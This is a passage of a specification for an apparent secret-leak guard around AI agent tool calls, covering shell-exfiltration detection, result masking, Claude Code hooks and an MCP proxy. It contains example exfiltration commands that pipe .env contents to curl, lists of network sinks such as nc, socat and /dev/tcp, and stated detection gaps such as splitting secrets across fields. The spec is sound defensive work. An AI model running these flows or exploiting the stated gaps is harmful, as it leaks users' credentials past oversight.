`check_tool_call(tool_name, arguments, *, session_id=None, block_sensitive_reads=False, monitor=False) -> None`:

- Blocking happens before the tool runs. `tool_name` must be a non-empty string; otherwise raise `ValueError`. Sanitize the tool name for display by replacing characters outside `[A-Za-z0-9_.-]` with `_`, truncating to 64 characters, and using `tool` when empty.
- Extract fields from `arguments` with base `arguments` (skip when `arguments` is `None`). Entropy findings are exempted only for exact local-file tool names and only for local path tokens. A tool qualifies when the last `__`-separated segment of `tool_name`, lowercased, is one of `read`, `read_file`, `readfile`, `read_text_file`, `view`, `view_file`, `notebookread`, `notebook_read`, `get_file_contents`, `get_file_content`, `write`, `write_file`, `writefile`, `edit`, `edit_file`, `multiedit`, `multi_edit`, `notebookedit`, `notebook_edit`, `delete_file`, `move_file`, `create_file`, or `update_file`. For a qualifying tool, a field is entropy-exempt only when its path contains a filesystem path key segment (`file_path`, `filePath`, `filepath`, `notebook_path`, `path`, `paths`, `file`, `filename`, or `target_file`) and the field's text is one local path token: non-empty, no whitespace, no URL/URI scheme (a Windows drive such as `C:\` is allowed), does not start with `//` or `\\`, and contains `/` or `\` or starts with `~` or `.`. This keeps long local paths from being mistaken for high-entropy secrets. Exempt fields are still scanned for known signatures, generic assignments, and decoder or URL inspection with entropy disabled, and for exact and partial provenance matches; decoder inspection also runs on path-separator-delimited segments so an encoded known signature in a path segment is decoded and blocked. A non-entropy finding or a provenance match in a path token blocks the call (for example, a secret placed in a file name or a base64-encoded secret used as a directory name). URL or other non-local values in path-named fields, secret strings in path-named fields, and all fields of other tools (including names such as `read_url`, `read_page`, or `write_url` that are not in the exact list) are scanned with entropy enabled. Path fields are still used by result observation for access events. For each field, call `build_findings` with the detector and memory, `include_entropy=false` for entropy-exempt path tokens, `mode="guard"`, fixed destination `tool:<source>:<safe-tool-name>` at line 1, column 1, context `"tool:<path>"`, and the guard `workspace_root`. Fields are scanned independently with no cross-field concatenation; partial matching needs a contiguous run at least as long as the configured n-gram size, so a known secret split into shorter fragments or spread across separate fields can evade partial matching. Aggregate all deterministic (exact and unmatched) and partial findings across fields in field order. If any finding exists, raise `LeakBlockedError(findings, reason="Agent tool call blocked")` before the tool has any side effect. Blocked arguments are never recorded as provenance.
- With `block_sensitive_reads=true`, read-like tools (the names in the `observe_tool_result` read list, including names starting with `read_`) add a finding for each sensitive path value in `arguments` path keys (`file_path`, `filePath`, `filepath`, `notebook_path`, `path`, `paths`, `file`, `filename`, or `target_file`). Path values are expanded and normalized as in result observation against `workspace_root`, without resolving symlinks. For shell-like tools, each command field analyzed by the shell guard also produces a finding when the lexical analysis recognizes a sensitive read: an input redirection from a sensitive or tainted file, or a reader/copy/source command with a sensitive or tainted file operand, including nested `-c` scripts, groups, and substitutions. Each read-gate finding has `secret_type="SENSITIVE_FILE_READ"`, `masked_value="n/a (sensitive file read)"`, `detector="sensitive_read_guard"`, `confidence=0.9`, `match_kind=MatchKind.UNMATCHED`, no origins, the normal fixed guard destination, `context="tool:<field path>"`, and the guard remediation comment. Read findings contain no file path, command text, or raw value. When every finding is a read-gate finding, the block reason is `Sensitive file read blocked`; otherwise the normal `Agent tool call blocked` reason is used. The gate never opens files, resolves symlinks, or stores provenance.
- With `monitor=true`, when the assembled findings are non-empty, `check_tool_call` does not raise `LeakBlockedError`. It computes `forensics.monitor_finding_hash` for each finding, deduplicates by `(category, finding_hash)` within that call, records the sanitized tool name and each pair once in `monitor_counts`, and returns `None`. All checks still run, including shell side-effect checks and the sensitive-read gate when `block_sensitive_reads=true`. Clean calls write no monitor rows. All increments for one call are one atomic batch; if recording fails, raise a safe `LeakTraceError`, do not let the call continue, and commit no count for that call. `monitor` defaults to false; with monitor off, behavior is unchanged.
- No semantic analysis runs, arguments are never modified, and no raw value appears in the error.

**Shell side-effect guard** (part of `check_tool_call`, implemented in the `shell_guard/` package):

- Scope: a tool is shell-like when the last `__`-separated segment of `tool_name`, lowercased, is one of `bash`, `sh`, `zsh`, `dash`, `ksh`, `fish`, `shell`, `terminal`, `run_shell`, `run_command`, `execute_command`, `exec`, `exec_command`, `shell_command`, `command`, `run_bash`, `run_terminal`, `execute_bash`, `execute_shell`, `run_bash_command`, `shell_exec`, or `run_terminal_command`; or when any earlier `__`-separated segment, lowercased, is `shell`, `bash`, or `terminal`. For shell-like tools, analyze string fields whose extracted path contains a mapping key segment `command`, `cmd`, `script`, `shell_command`, `commands`, or `input`, plus a top-level string field whose path is exactly `arguments` (a valid JSON object/array string is handled through its decoded fields, including decoded list-item paths; shell text such as `[ -f .env ] ...` or `{ cat .env; } | ...` is analyzed directly). Other fields (such as descriptions, titles, and timeouts) are not shell-analyzed. The analysis is lexical and data-flow based; it never reads files, resolves symlinks, alters arguments, or records provenance.
- Limits and failure policy: a shell field longer than 200,000 characters, a nested group, loop, injected target command, or `-c`/`eval`/`source` script deeper than 8 levels, more than 128 active command/process substitutions in one field, more than 64 analyzed loop-body passes in one field (shared across nested constructs), an unterminated or dynamic-delimiter heredoc, mismatched loop keywords, or any other parse failure (unterminated quote, unmatched group, or active substitution) fails closed with a shell finding. Single-quoted text is literal and is not treated as an active substitution; `$(...)`, backticks, and unquoted `<( ... )`/`>( ... )` are active and analyzed recursively. Backticks and `$(...)` inside double quotes are active. Limits apply per command field; exceeding any limit sets the unsafe result and never raises or hangs.
- Parsing and taint model: lex as POSIX shell with quote-aware tokens, so quoted metacharacters such as `'|'`, `'>'`, `';'`, `'('`, and `'{'` are literal arguments and never operators, groups, or redirects. Newlines, `;`, `&&`, `||`, `&`, `|`, and `|&` separate commands and pipelines. Grouping parentheses or braces are extracted as group commands; a group's stdout is tainted when any command in it is tainted, and its unsafe result and tainted-file writes propagate. Strip leading `NAME=value` assignments and wrappers `builtin`, `env`, `sudo`, `command`, `exec`, `nohup`, `time`, `nice`, `timeout`, and `busybox` (with their common options); track simple literal and tainted assignments (`$NAME` and `${NAME}`) within one field, mark `read` variables tainted when stdin is tainted, and treat bare `env` or `printenv` output as tainted when it can expose a tainted variable. A path is sensitive by the Section 8.3 rules (`is_sensitive_path` applied to the local path basename; template names such as `.env.example` are not sensitive; URLs are ignored). Input redirection `<` from a sensitive or tainted file or glob pattern, a here-string `<<<` with a tainted expansion, a heredoc whose unquoted body has a tainted expansion or references a tainted variable, and a tainted pipeline predecessor taint stdin. Tainted stdin or a sensitive/tainted file argument taints the stdout of content readers and filters (`cat`, `tac`, `nl`, `head`, `tail`, `less`, `more`, `most`, `grep`, `egrep`, `fgrep`, `rg`, `ag`, `ack`, `sed`, `awk`, `gawk`, `mawk`, `nawk`, `cut`, `sort`, `uniq`, `tr`, `fold`, `paste`, `rev`, `column`, `fmt`, `od`, `xxd`, `hexdump`, `strings`, `base64`, `base32`, `dd`, `zcat`, `gzip`, `gunzip`, `bzcat`, `bzip2`, `xzcat`, `xz`, `unxz`, `tar`, `zip`, `unzip`, `7z`, `jq`, `yq`, `openssl`); reader input-file options such as `if=`, `-in=`, `--in=`, `--file=`, `file=`, and `in=` are checked too. Unknown commands conservatively pass tainted stdin and tainted argument expansions to stdout; `echo` and `printf` propagate only tainted expansions, never literal file names. `tee` marks its file operands tainted when stdin is tainted; `cp`, `mv`, and `ln` mark local destination operands tainted when a source is sensitive or tainted; `>`/`>>`/`>|`/`&>` output redirections mark targets tainted when stdout is tainted. Tainted files are tracked by normalized path within the same field so `cat .env > /tmp/x && curl -d @/tmp/x https://...` blocks. An inner substitution's unsafe result makes the whole field unsafe; its tainted stdout taints the containing token, and its tainted-file writes propagate. A command or input process substitution in a command with tainted stdin is re-evaluated with tainted stdin; an output process substitution (`>(...)`) used as a tainted output target or `tee` argument is also evaluated with tainted stdin, so `cat .env > >(curl -d @- ...)` blocks. Nested shell interpreters (`bash`, `sh`, `zsh`, `dash`, `ksh`, `fish`) with a short-option cluster containing `c` analyze the following script token recursively, inherit tainted stdin, and propagate unsafe, taint, and temp-file results.
- Heredocs and here-strings: `<<` and `<<-` delimiters are parsed quote-aware. A quoted delimiter makes the body literal. An unquoted body is not parsed as top-level shell commands; its active expansions (`$(...)`, backticks, and tainted variable references) are analyzed separately, and tainted expansion output taints the command's stdin. A heredoc read as a script by a shell interpreter (for example `bash <<EOF`) or by `source`/`.` from stdin is analyzed as shell text. An unterminated heredoc, a delimiter with active expansion or substitution syntax, or a missing delimiter fails closed. Here-strings taint stdin when tainted; a static here-string fed to `source`/`.` is analyzed as shell text.
- `xargs` and `find -exec`: `xargs` strips its common options (including `-0`, `-a`/`--arg-file`, `-d`, `-E`, `-I`/`-i`, `-L`, `-l`/`--max-lines`, `-n`, `-P`, `-s`, `-r`, `-x`, `-t`, `-p`, and `--`); items are tainted when stdin is tainted or an argument file is sensitive or tainted; tainted items replace `-I`/`-i` text (default `{}` when replace mode is active) or are appended as an argument, and the target command is analyzed recursively (default `echo` when no target is given). `find` skips `-L`/`-H`/`-P`, `-D`, `-O`, and `--` global options before start paths, and treats a file result as sensitive or tainted when a start path is sensitive/tainted or a `-name`/`-iname`/`-path`/`-wholename`/`-regex` pattern can match a sensitive or tainted path; `-exec`, `-execdir`, `-ok`, and `-okdir` command lists terminated by `;` or `+` are analyzed recursively with `{}` replaced by a tainted placeholder when needed, and the target's unsafe result and stdout taint propagate to `find` stdout. For recursive target commands, sensitive, tainted, or glob positional operands (`$0`, `$1`, `${1}`, `$@`, `$*`) are tainted inside `-c` scripts, and any remaining tainted target or placeholder is fail-closed for shell interpreters.
- `eval` and `source`: `eval` joins its argument words with spaces and analyzes the result as shell text in the current state. A tainted `eval` argument or an active substitution/process-substitution placeholder in an argument fails closed. `source`/`.` of a process-substitution operand analyzes a static `echo`/`printf` script output as shell text and fails closed for non-static or tainted process substitutions. `source`/`.` of a stdin path (`/dev/stdin`, `/dev/fd/0`, `/proc/self/fd/0`, or `-`) analyzes a heredoc or here-string body as shell text. A tainted, glob, or brace-expanded source operand fails closed; plain local-file `source` keeps read-gate behavior without blocking by itself.
- Encoder and archive outputs: when input is sensitive, tainted, or tainted stdin, reader/encoder commands mark named output artifacts as tainted: `dd` `of=PATH`, `openssl -out PATH` (and `-out=PATH`), `gzip`/`bzip2`/`xz` implicit suffix outputs or `-S` suffix (`-c`/`--stdout`/`-t`/`-l` skip file marking), `zip` archive operand, `tar` archive from `-f`/`--file` or clustered/old-style option forms for create/append/update modes, `7z` archive for `a`/`u`, and the second positional operand of `xxd` when present. Archive inputs of `.`, `..`, `/`, or a trailing-slash path also mark the archive output as tainted. `zip` skips option values such as `-P`, `-x`, `-i`, `-b`, `-n`, and `-t` before the archive operand. Local-only `cp`/`mv`/`ln` handle `-t`/`--target-directory` and mark the target directory and joined target/basename path as tainted. Tainted paths later used by readers, copies, or network sinks block.
- Extra file descriptors: input redirections `N<`, `N<>`, `N<<<`, heredocs, and input duplications `N<&M` are tracked; `exec` redirections persist in the field, while other command redirections apply only to that command. A sensitive or tainted fd N also registers `/dev/fd/N` and `/proc/self/fd/N` as tainted paths, so `curl -d @/dev/fd/3`, `cat <&3`, and similar uses block, including after `exec 3< .env`. `read -u N`/`-uN` and `mapfile`/`readarray` read from tracked fd N or stdin and taint assigned variables, and loop redirects apply to condition and body commands. Output fd duplication is not modeled beyond existing stdout redirection tracking.
- Globs and expansions: path tokens containing glob metacharacters (`*`, `?`, `[`) are matched conservatively against sensitive basename/path rules (including concrete samples for patterns such as `.env.st*` and `prod-*.pem`), known sensitive candidates, and recorded tainted paths (for example `/tmp/leak-*`). ANSI-C quoting (`$'...'`) is decoded. Path tokens with brace expansions are expanded conservatively up to a bound before matching. Glob and brace matching applies to reader operands, copy sources, input redirections, `find` patterns, and sink file arguments such as `curl -d @.e*`. Quoted glob text may also be treated as a pattern conservatively.
- Loops and control keywords: `for NAME in WORDS; do BODY; done`, `while COND; do BODY; done`, and `until COND; do BODY; done` are parsed. `for` assigns each iterable value (including tainted expansions, sensitive paths, or glob patterns) to `NAME` before body analysis; tainted values mark `NAME` tainted. `while`/`until` condition state (such as a tainted `read` variable) flows into the body. Loop stdout is tainted when any analyzed condition or body output is tainted; input redirects on `done` apply to the condition and body; pipelines into and out of a loop carry stdin/output taint. Nested loops and recursive target analysis count toward the depth cap; loop body analysis consumes the shared 64-pass cap and exceeding it fails closed. Leading unquoted `if`, `then`, `elif`, `else`, and `!` keywords are stripped before command analysis so the commands that follow are still checked; unmatched `do`/`done`/loop headers fail closed.
- Network sinks block on any tainted argument expansion. In addition: `curl` blocks when a file-bearing option reads a sensitive or tainted path, or reads stdin with tainted stdin: `-d`/`--data`/`--data-ascii`/`--data-binary`/`--json` with `@file` or `@-`; `--data-urlencode` and `--url-query` with `@file`, `name@file`, `@-`, or `name@-` (leading `@` or `@` before `=`); `-F`/`--form` with `name=@file`, `name=<file`, `name=@-`, or `name=<-` (filename ends at `;`, comma-separated files are each checked, optional surrounding quotes stripped); `-T`/`--upload-file` with a path or `-`; and `-K`/`--config` with a sensitive or tainted path. Short `curl` options may be attached (`-d@.env`) or clustered (`-sd @-`). Stdin markers are `-`, `/dev/stdin`, `/dev/fd/0`, and `/proc/self/fd/0`. A plain `curl URL` with tainted stdin does not block. `wget` blocks on a sensitive or tainted `--post-file` or `--body-file` path, or on `-` with tainted stdin. `nc`, `ncat`, `netcat`, `telnet`, and `ssh` block when stdin is tainted. `socat` blocks when any argument is tainted, or when a network address (`TCP`, `TCP4`, `TCP6`, `UDP`, `UDP4`, `UDP6`, `SSL`, `OPENSSL`, `SOCKS`, `SOCKS4`, `SOCKS4A`, `SOCKS5`, `SCTP`, `DCCP`, including `-LISTEN` forms) is combined with a sensitive/tainted `FILE:`/`OPEN:`/`GOPEN:` path, a `-`/`STDIN`/`STDIO` address with tainted stdin, or an `EXEC:`/`SYSTEM:`/`SHELL:` command whose analysis is unsafe or produces tainted stdout. `scp` and `rsync` block on a sensitive or tainted local file operand when a remote `host:` operand is present; local-only copies track their destination as tainted and do not block by themselves. `openssl s_client` blocks when stdin is tainted. Tainted stdout written to `/dev/tcp/...` or `/dev/udp/...` through output redirection, `tee`/`sponge`, or `cp`/`mv`/`ln` also blocks. `curl` and `wget` consume stdin only through their stdin file options; `nc`-family, `ssh`, and `openssl s_client` consume it directly.
- Safe local behavior is allowed: reading `.env` without a network sink (`cat .env`, `cat .env | grep KEY`), uploading a non-sensitive file, piping non-sensitive output, literal `echo .env`, template files (`.env.example`), and a plain network request without tainted input do not cause a shell finding. A literal secret in the command is still reported by the normal detector; a shell flow finding can appear with it.
- Finding shape: each unsafe shell field adds one `ForensicFinding` with `secret_type="SHELL_EXFILTRATION"`, `masked_value="n/a (shell side effect)"`, `detector="shell_guard"`, `confidence=0.9`, the normal fixed destination `tool:<source>:<safe-tool-name>` at line 1, column 1, `context="tool:<path>"`, `match_kind=MatchKind.UNMATCHED`, no origins, and the normal guard remediation comment. Findings contain no command text, file path, or raw value. All findings are aggregated and raise `LeakBlockedError(findings, reason="Agent tool call blocked")` before the tool runs.

`observe_tool_result(tool_name, arguments, result, *, session_id=None, call_id=None, cwd=None) -> None`:

- Inbound handling after a tool succeeds; never blocks on secret content. `tool_name` must be a non-empty string. `call_id` must be a string or `None`. Source location is `tool:<source>:<safe-tool-name>` plus `:<safe-call-id>` when a non-empty call ID is present; tool and call components use the same sanitization and 64-character cap.
- Sensitive file access: determine the tool action from the last `__`-separated segment of `tool_name`, lowercased. Read-like names: `read`, `read_file`, `readfile`, `read_text_file`, `view`, `view_file`, `notebookread`, `notebook_read`, `get_file_contents`, `get_file_content`, or names starting with `read_`. Write-like names: `write`, `write_file`, `writefile`, `edit`, `edit_file`, `multiedit`, `multi_edit`, `notebookedit`, `notebook_edit`, `delete_file`, `move_file`, or names starting with `write_`, `edit_`, `create_file`, `update_file`, `delete_file`, `move_file`. For these tools only, collect string paths from `arguments` keys `file_path`, `notebook_path`, `path`, `paths`, `file`, `filename`, and `target_file` (a list/tuple of strings is allowed for path-list keys). Expand `~`; resolve relative paths against `cwd` when supplied (absolute, or relative to `workspace_root` when `cwd` is relative) and otherwise against `workspace_root`. Normalize with OS rules without resolving symlinks. Store a path inside `workspace_root` relative to it in POSIX form; store others as normalized absolute POSIX paths. If the path matches the sensitive-path rules in Section 8.3, sanitize the stored path with `sanitize_file_access_path(path, detector=resolved.detector)` before deduplication and call `record_file_access(file_path, safe-tool-name, "read"|"write", session_id=<effective session>, source_location=<call location>, ttl_days=[memory].ttl_days)`. A known secret embedded in a directory or file name is therefore stored and displayed only as its masked preview. Deduplicate the same sanitized path within one call. No file contents are stored, and non-sensitive paths are ignored.
- Result provenance: extract fields from `result` with base `result` (skip when `result` is `None`). Run the deterministic detector on each field. For local-file tools, fields whose extracted path contains a path key segment (`file_path`, `filePath`, `filepath`, `notebook_path`, `path`, `paths`, `file`, `filename`, or `target_file`) and whose text is one local path token run with entropy disabled only; known signatures, decoders, and path-segment checks still run, and partial provenance is not suppressed. This prevents a long temporary path in a Read result from becoming a recorded secret. Record each distinct candidate SHA-256 once per call with `source_type=TOOL_CALL`, `source_location=<call location>`, `session_id=<effective session>`, `secret_type=candidate.secret_type`, and the configured TTL via `memory.record`. This applies to every successful tool result, not only sensitive-file reads, so a secret that enters agent context can be matched later as exact or partial provenance. Record no finding and do not block. Attach the call's access events to this origin per Section 6.6.
- `cwd` affects only relative sensitive-path normalization; it defaults to `workspace_root`. All raw values stay in process memory.

`mask_tool_result(result, *, preserve_keys=False, tool_name=None) -> tuple[Any, bool]`:

- Return `(masked_result, changed)` without modifying `result`; `changed` is true only when at least one secret span was replaced. This method never blocks and never records provenance by itself; the MCP proxy and the Claude post-tool-use mask hook call `observe_tool_result` first.
- Walk all string values and mapping keys in `result`, including nested dicts, lists, and tuples. When `preserve_keys=true`, a mapping key that would change fails closed with a safe `LeakTraceError` instead of being replaced, because the post-tool-use hook must keep the tool output shape. When `tool_name` names a local-file tool, string values in path-key fields that are single local path tokens skip entropy masking only; known signatures, decoders, and provenance masks still apply. This keeps a Read result `filePath` intact while still masking a secret embedded in a file name. For each string, replace every detected span with its masked preview (`first4****last4`, or `****` for values of 8 characters or fewer). Spans are the union of deterministic detector candidates (signatures, generic assignments, entropy, decoder results, and URL-inspected results) and active partial provenance matches from memory. Deterministic candidates keep their spans; partial matches are selected with the shared Section 10.2 overlap rule (highest `ngram_hits`, then longest span, then earliest start) and exclude deterministic spans. Provenance matches use the stored masked preview. Masked previews already present do not match again. If container nesting exceeds depth 32, fail closed with a safe `LeakTraceError` instead of returning unprocessed content.
- A string that starts with `{` or `[` after leading whitespace and is at most 2,000,000 characters is parsed as JSON. Decoded keys and string values are masked recursively (so JSON escape sequences cannot hide a secret), and when nested masking changes the decoded value, the string is replaced with compact JSON encoding of the masked decoded value (`ensure_ascii=false`). If direct span masking alone changed the string, return that directly masked string. If parsing raises `RecursionError`, if a JSON-looking string exceeds 2,000,000 characters, or if masked content cannot be serialized or encoded, fail closed with a safe `LeakTraceError` or `-32603`; no raw value is returned or printed.
- Raw values stay in process memory. Non-string JSON scalars stay unchanged. Strings that do not start with `{` or `[` are masked with direct span detection only. Masking has no semantic layer and relies on detector coverage plus provenance n-gram matching.

**Claude Code hook adapter**

`parse_claude_hook_input(raw, event) -> ClaudeHookEvent` and `handle_claude_hook(raw, event, *, guard=None, mask_results=False, block_sensitive_reads=False, monitor=False) -> dict[str, Any] | None` parse and handle one Claude Code hook payload; the CLI uses them:

- `event` is `pre-tool-use` or `post-tool-use`; any other value raises `ValueError`. `mask_results` is valid only with `post-tool-use`; `block_sensitive_reads` and `monitor` are valid only with `pre-tool-use`; other combinations raise `ValueError`. `raw` must be a string of at most 10,000,000 characters and a JSON object; otherwise raise `LeakTraceError` with a safe message. Errors never echo the input.
- Payload fields: required non-empty string `tool_name` (at most 256 characters) and object `tool_input`; optional string `session_id` (sanitized with the Claude session rule: characters outside `[A-Za-z0-9_-]` become `_`, max 64, empty becomes `None`), optional string `tool_use_id` (call ID), optional `cwd` string, optional object `mcp_server` (present only on MCP tool payloads), and optional `tool_response` (any JSON value; absent becomes `None`). Each optional field, when the key is present, must have its stated type: `session_id`, `tool_use_id`, and `cwd` must be strings (including empty strings; `null`, numbers, booleans, arrays, and objects are invalid), and `mcp_server` must be an object. If `hook_event_name` is present it must equal `PreToolUse` for pre and `PostToolUse` for post. `cwd` is used only when it names an existing directory; otherwise resolution uses the process cwd. A missing or invalid field raises `LeakTraceError` with a safe message that names the field only, never its value.
- For pre: create `ToolGuard(source="claude-code", root=<hook cwd or None>)` when no guard is injected, call `check_tool_call(tool_name, tool_input, session_id=<sanitized session>, block_sensitive_reads=block_sensitive_reads, monitor=monitor)`, and close an owned guard. Return `None`. With `monitor=true`, would-be blocks are recorded and the hook returns `None` so the tool call continues; malformed input, configuration, memory, or count-write errors still raise and fail closed.
- For post without masking: call `observe_tool_result(tool_name, tool_input, tool_response, session_id=<sanitized session>, call_id=tool_use_id, cwd=<hook cwd>)` with the same guard lifecycle and return `None`.
- For post with masking: observe the result first with the same call, then call `mask_tool_result(tool_response, preserve_keys=true, tool_name=<tool_name>)`. If nothing changed, return `None`. If a value changed and the response shape can be replaced safely, return `{"hookSpecificOutput":{"hookEventName":"PostToolUse","updatedToolOutput":<masked response>}}`. A changed response is safe to replace when the top-level response is an object, or when the payload has `mcp_server` and the response is a string or array. If parsing, guard resolution, observation, masking, key preservation, shape checking, or output construction fails, return `{"continue":false,"stopReason":"leaktrace stopped the turn because tool output could not be masked safely."}` instead of raising; the Claude Code turn then stops before the next model call. No exception detail or raw value appears in this output. The mask path never prints raw values and never edits input files.

**MCP stdio proxy (`leaktrace.mcp_proxy`)**

`run_mcp_proxy(argv, *, root=None, mask_results=False, block_sensitive_reads=False, monitor=False) -> int` runs `argv` as a child process with `shell=False`, piped stdin/stdout, inherited stderr, and unchanged cwd. It resolves `ToolGuard(source="mcp", root=root)` before starting the child. A missing/empty command or spawn failure raises `LeakTraceError` with a safe message that contains no argv or exception detail. The proxy speaks newline-delimited JSON-RPC 2.0 on its own stdin/stdout. Client and server streams are pumped concurrently; lines are limited to 10,000,000 bytes (excluding the trailing newline), blank lines are ignored, and stdout writes are serialized. Protocol messages other than client `tools/call` and matching server results are forwarded byte-for-byte unchanged. On client EOF the child stdin is closed; the proxy waits up to 2 seconds for the child to exit, then terminates it, then kills it after another 2 seconds, and returns the child's exit code (or 1 when terminated by a signal).

- Client-to-server line handling:
  - Blank lines are ignored. Oversize lines, invalid UTF-8 or invalid JSON, JSON scalars, and JSON arrays (batch requests) are rejected fail-closed and not forwarded: malformed/oversize lines get a JSON-RPC error with `id: null`, code `-32700`, message `Parse error`; scalars and arrays get `id: null`, code `-32600`, message `Invalid Request`. Error messages are static and contain no input.
  - For a JSON object with `"method":"tools/call"`: derive `tool_name` from `params.name` when it is a non-empty string, else `"unknown"`; scan `params.arguments` when that key is present, otherwise scan `params` (or the whole `params` value). Call `check_tool_call(tool_name, arguments, session_id=None, block_sensitive_reads=block_sensitive_reads, monitor=monitor)`. If blocked, do not forward; when the request has `"id"`, send `{"jsonrpc":"2.0","id":<id>,"error":{"code":-32001,"message":<safe LeakBlockedError message>}}`; a blocked notification (no id) is dropped. With `monitor=true`, would-be blocks are recorded and no `-32001` response is sent: the original line is forwarded and remembered for result observation as an allowed call. `monitor` is opt-in, defaults to false, and may be combined with `--mask-results` and `--block-sensitive-reads`. If the guard raises any other exception, do not forward; when the request has `"id"`, send code `-32603` with message `leaktrace tool guard error`; notifications are dropped. Error responses never include raw arguments or exception details.
  - For an allowed `tools/call` with an `"id"`, remember `(tool_name, arguments)` keyed by the canonical JSON encoding of the id before forwarding. Forward the original line to the child. Other client JSON objects (including responses to server-initiated requests and notifications) are forwarded unchanged.
- Server-to-client line handling without masking (`mask_results=false`): forward lines unchanged, except for a JSON object response with `"id"` and no `"method"` whose id matches a remembered tool call. Remove the remembered call. If the response has `"result"` and no `"error"`, call `observe_tool_result(tool_name, arguments, result, call_id=<request id string>, cwd=None)`; use the request id string itself for a string id, otherwise its compact JSON encoding. If observation raises any exception, replace the result with a JSON-RPC error response for the same id with code `-32603` and message `leaktrace tool guard error`; do not forward the result. Otherwise forward the original line. Server-initiated requests, notifications, other lines, and batch arrays pass through unchanged. Only mask mode inspects unmatched responses or fails closed on uninspectable server lines.
- Server-to-client line handling with masking (`mask_results=true`): for a non-blank server line that is invalid UTF-8/JSON, a JSON scalar, or a JSON array, do not inspect or forward it; send a JSON-RPC error with `id: null`, code `-32603`, and message `leaktrace tool guard error`. JSON objects with `"method"` or without `"id"` remain server-initiated requests/notifications and pass through unchanged. For a JSON object response with `"id"` and no `"method"`: remove the remembered tool-call entry when its id matches. If the response has neither `"result"` xor `"error"` (including objects with both keys), do not forward it; send the generic `-32603` error for the same id. If it has `"result"` and no `"error"`, call `observe_tool_result` only when a remembered tool call matched, then call `mask_tool_result` on the result with the remembered tool name when present. If it has `"error"` and no `"result"`, call `mask_tool_result` on the error with the remembered tool name when present. If observation or masking raises any exception, or the response cannot be re-encoded, send the generic `-32603` error for the same id and do not forward the raw payload. When masking changed nothing, forward the original line byte-for-byte. When masking changed the payload, replace `"result"` or `"error"` with the masked value and forward the compact JSON encoding of the same response object (same `id` and other fields). Thus masked mode protects result/error payloads even when the response id does not match a remembered tool call, and fails closed on malformed lines, batch arrays, mixed payloads, and over-depth or over-cap results.

## 10. Git, CI, and log scanning

### 10.1 Git invocation and shared rules

`git_scanner.py` exposes:

- `scan_staged(repo_root, detector, memory, *, config=None, semantic=None) -> ScanReport`
- `scan_unpushed(repo_root, detector, memory, *, config=None, semantic=None) -> ScanReport`
- `scan_ci_range(repo_root, base, head, detector, memory, *, config=None, semantic=None) -> ScanReport`
- `scan_logs(path, workspace_root, detector, memory, *, config=None, semantic=None) -> ScanReport`

Exact helper names may vary, but these four top-level operations are the testable contract. Scanner functions perform detection, lineage lookup, optional semantic analysis, and finding assembly. They do **not** run the indexers; `cli.py` runs enabled indexers before calling them. Tests that call scanner functions directly must seed memory explicitly or accept unmatched findings.

- Run every Git command as an argument list with `cwd=repo_root`, `shell=False`, `git --no-pager -c core.quotePath=false ...`, and an environment that sets `LC_ALL=C` and `GIT_TERMINAL_PROMPT=0`. Capture bytes and decode with UTF-8 replacement. Do not include arbitrary file contents in error messages. A failed Git command raises `ScannerError` with the operation and a short exit status/stderr summary (never diff content or environment secrets).
- Resolve the repository root with `git rev-parse --show-toplevel`. Git scan modes require a work tree; `--log` does not. Git object IDs accepted from commands must match `^[0-9a-f]{40,64}$` before reuse in later argument lists.
- Every diff command uses `--unified=0 --no-color --no-ext-diff --no-textconv --find-renames` and fixed prefixes `--src-prefix=a/ --dst-prefix=b/`. Only added lines are scanned (D-08). Removed lines and unchanged context never create findings.
- All destination paths from Git are POSIX paths relative to `repo_root`. Source files and logs never appear raw in warnings. Finding `commit` is the full lowercase commit SHA for unpushed and CI findings, and `None` for staged findings.
- `blocks_scanned` counts scan units: added-line diff runs (hunks with added lines) for Git modes, physical lines for log files. `commits_scanned` is the number of processed non-merge commits for unpushed, the commit count in `merge_base..head` for CI, and 0 for staged/log. `files_scanned` is the number of distinct destination paths with added-line hunks for Git modes, or files actually read for log mode. Counts are informational. Keep pure helpers separate from subprocess calls: unified-diff parsing, log file enumeration/classification, and line-aligned semantic chunking must be callable without a Git repository. Unit tests in `test_git_scanner.py` cover these helpers directly, and end-to-end tests cover real repositories.

### 10.2 Finding assembly and lineage

`forensics.py` owns this procedure, the lineage and file-access attachment, semantic-to-finding conversion, and the remediation helper. It is shared by the guard (per extracted field) and scanners (per scan unit). `cli.py` only renders the findings. A scan unit is a single field, a line, or a hunk's added-line text with a line-offset map.

1. Run `detector.detect(unit_text)` to get deterministic candidates. A caller may disable entropy candidates (`include_entropy=false`); the live guard does this for entropy-exempt local path tokens. Signature, generic-assignment, decoder, URL, and partial-provenance handling still run, and detected candidates still use exact provenance lookup.
2. For each candidate, compute `secret_sha256(candidate.raw)` and call `memory.lookup_exact_sha(sha)` for active entries. If entries exist, emit a finding with `match_kind="exact"`, the candidate's `secret_type`, `masked_value` equal to the candidate's masked preview (identical to the entries' mask for the same raw value), the candidate's detector/confidence, and origins from all active entries (oldest first). If none exist, emit `match_kind="unmatched"` with empty origins and the candidate's type, mask, detector, and confidence.
3. Record the spans of all deterministic candidates (exact and unmatched). Call `memory.match_partial(unit_text, exclude_spans=<candidate spans>)`. For each returned partial match, emit a finding with `match_kind="partial"`, `detector="memory"`, `signature=None`, `confidence=0.70`, `secret_type` and `masked_value` from the oldest matching provenance entry, and all active origins for that `secret_sha256`. Partial match spans cannot overlap deterministic candidates. If two partial matches overlap, keep the one with more `ngram_hits`, then the longer span, then the earliest start.
4. Convert raw text offsets to 1-based `(line, column)`: for a line unit, line is the unit's line number and column is `offset + 1`; for hunk added-line text, use the hunk's first added new-file line and the cumulative line-start offsets in the joined added text. Multi-line candidates report their start line and column.
5. Finding fields: `secret_type`, `masked_value`, `detector`, `confidence`, `destination_file`, `destination_line`, `destination_column`, `match_kind`, `origins`, `remediation`, `explanation=None` (except semantic findings), `commit`, and `context`. `context` may carry `markdown_image`, `html_image`, or URL encoding details from a candidate; otherwise it is `None` for scans. Guard findings use the contexts defined in Section 9. `remediation` is always populated by the helper in Section 11.5; guard findings use mode `guard`.
6. For each origin, attach `file_access` evidence using Section 6.6 and sort origins oldest first. Deduplicate origins by `(source_type, source_location, session_id)`. Partial findings have no detector-specific candidate, so no extra signature/encoding data is required in the public finding model.
7. Semantic findings (Section 7.2) are appended separately. They never get origins or a `masked_value` derived from scanned text.

Final report ordering is stable sort by `(destination_file, destination_line, destination_column, commit or "", secret_type, match_kind)`. Findings from different commits at the same path/line remain separate. Remediation strings are generated by the shared helper in Section 11.5.

### 10.3 Unified diff parsing

